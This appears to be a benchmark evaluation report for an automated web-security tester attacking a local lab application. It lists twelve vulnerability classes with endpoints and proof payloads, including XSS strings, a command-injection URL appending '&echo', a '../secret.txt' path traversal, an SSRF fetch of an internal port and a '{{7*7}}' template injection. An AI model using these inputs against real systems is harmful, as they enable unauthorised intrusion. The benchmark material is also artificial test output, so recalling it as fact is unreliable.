# WebSecBench — evaluation report

- Target: `http://127.0.0.1:5001`
- **Detection**: recall 100.0% (12/12), precision 100.0%, false positives 0, unverified claims 3
- **Exploitation**: ASR 100.0% (12/12), impact score 100.0% (34/34 points), exploit false positives 0
- Matched (found): WSB-01, WSB-02, WSB-03, WSB-04, WSB-05, WSB-06, WSB-07, WSB-08, WSB-09, WSB-10, WSB-11, WSB-12
- Discovered (finding stage verified): none
- Exploited: WSB-01, WSB-02, WSB-03, WSB-04, WSB-05, WSB-06, WSB-07, WSB-08, WSB-09, WSB-10, WSB-11, WSB-12
- Found but not exploited: none
- Missed: none

## Attack outcomes

| ID | Class | Severity | Endpoint | Found | Exploited | Proof |
|---|---|---|---|---|---|---|
| WSB-01 | sqli | critical | `POST /login` | yes | yes | `WSB{admin-panel}` |
| WSB-02 | reflected_xss | medium | `GET /search` | yes | yes | `<script>alert(1)</script>` |
| WSB-03 | stored_xss | high | `POST /guestbook` | yes | yes | `<img src=x onerror=alert(1)>` |
| WSB-04 | idor | high | `GET /api/users` | yes | yes | `S3cr3tAdmin!` |
| WSB-05 | command_injection | critical | `GET /ping` | yes | yes | `WSB_CMD` |
| WSB-06 | path_traversal | high | `GET /files` | yes | yes | `WSB{path-traversal-secret}` |
| WSB-07 | ssrf | high | `GET /fetch` | yes | yes | `WSB{internal-ssrf-secret}` |
| WSB-08 | sensitive_data_exposure | medium | `GET /api/debug` | yes | yes | `WSB{internal-debug-token}` |
| WSB-09 | ssti | high | `GET /greet` | yes | yes | `49` |
| WSB-10 | open_redirect | medium | `GET /redirect` | yes | yes | `https://example.com/` |
| WSB-11 | unrestricted_upload | high | `POST /upload` | yes | yes | `WSB_UPLOAD` |
| WSB-12 | csrf | medium | `POST /account/email` | yes | yes | `attacker@lab.local` |

## Attack chains

- SQLi → admin session → `/admin` flag: achieved
- IDOR (admin password) → admin login → `/admin` flag: not achieved
- Flagship admin takeover: **ACHIEVED**

## Findings and exploit attempts

- **[exploit] sqli** — http://127.0.0.1:5001/admin — verified=False — evidence: `WSB{admin-panel}` — _SQLi admin login observed but no /admin flag afterwards_
- **[exploit] sqli** — http://127.0.0.1:5001/admin — verified=True — evidence: `WSB{admin-panel}` — proof: `WSB{admin-panel}` — _SQLi login as admin followed by /admin flag_
- **[exploit] reflected_xss** — http://127.0.0.1:5001/search?q=<script>alert(1)</script> — verified=True — evidence: `<script>alert(1)</script>` — proof: `<script>alert(1)</script>` — _HTML/JS payload reflected unescaped in /search_
- **[exploit] stored_xss** — http://127.0.0.1:5001/guestbook — verified=False — evidence: `<img src=x onerror=alert(1)>` — _no stored payload found on a later GET /guestbook_
- **[exploit] stored_xss** — http://127.0.0.1:5001/guestbook — verified=False — evidence: `<img src=x onerror=alert(1)>` — _no stored payload found on a later GET /guestbook_
- **[exploit] stored_xss** — http://127.0.0.1:5001/guestbook — verified=True — evidence: `<img src=x onerror=alert(1)>` — proof: `<img src=x onerror=alert(1)>` — _stored HTML/JS payload rendered on later GET /guestbook_
- **[exploit] idor** — http://127.0.0.1:5001/api/users/3 — verified=True — evidence: `S3cr3tAdmin!` — proof: `S3cr3tAdmin!` — _admin record (id=3) returned without authorization_
- **[exploit] command_injection** — http://127.0.0.1:5001/ping?host=127.0.0.1%26echo+WSB_CMD — verified=True — evidence: `WSB_CMD` — proof: `WSB_CMD` — _WSB_CMD appeared as its own stdout line from injected echo_
- **[exploit] path_traversal** — http://127.0.0.1:5001/files?name=../secret.txt — verified=True — evidence: `WSB{path-traversal-secret}` — proof: `WSB{path-traversal-secret}` — _secret.txt read outside files directory_
- **[exploit] ssrf** — http://127.0.0.1:5001/fetch?url=http%3A%2F%2F127.0.0.1%3A5002%2Fsecret — verified=True — evidence: `WSB{internal-ssrf-secret}` — proof: `WSB{internal-ssrf-secret}` — _server fetched internal-only service via /fetch_
- **[exploit] sensitive_data_exposure** — http://127.0.0.1:5001/api/debug — verified=True — evidence: `WSB{internal-debug-token}` — proof: `WSB{internal-debug-token}` — _internal debug token exposed by /api/debug_
- **[exploit] ssti** — http://127.0.0.1:5001/greet?name={{7*7}} — verified=True — evidence: `49` — proof: `49` — _Jinja expression {{7*7}} evaluated to 49_
- **[exploit] open_redirect** — http://127.0.0.1:5001/redirect?next=https://example.com/ — verified=True — evidence: `https://example.com/` — proof: `https://example.com/` — _external redirect Location controlled by next parameter_
- **[exploit] unrestricted_upload** — http://127.0.0.1:5001/upload — verified=True — evidence: `WSB_UPLOAD` — proof: `WSB_UPLOAD` — _uploaded probe.py served back from /uploads/probe.py_
- **[exploit] csrf** — http://127.0.0.1:5001/account/email — verified=True — evidence: `attacker@lab.local` — proof: `attacker@lab.local` — _user 2 email changed to attacker@lab.local without CSRF token_

_Chart: demo-pack/metrics.svg_
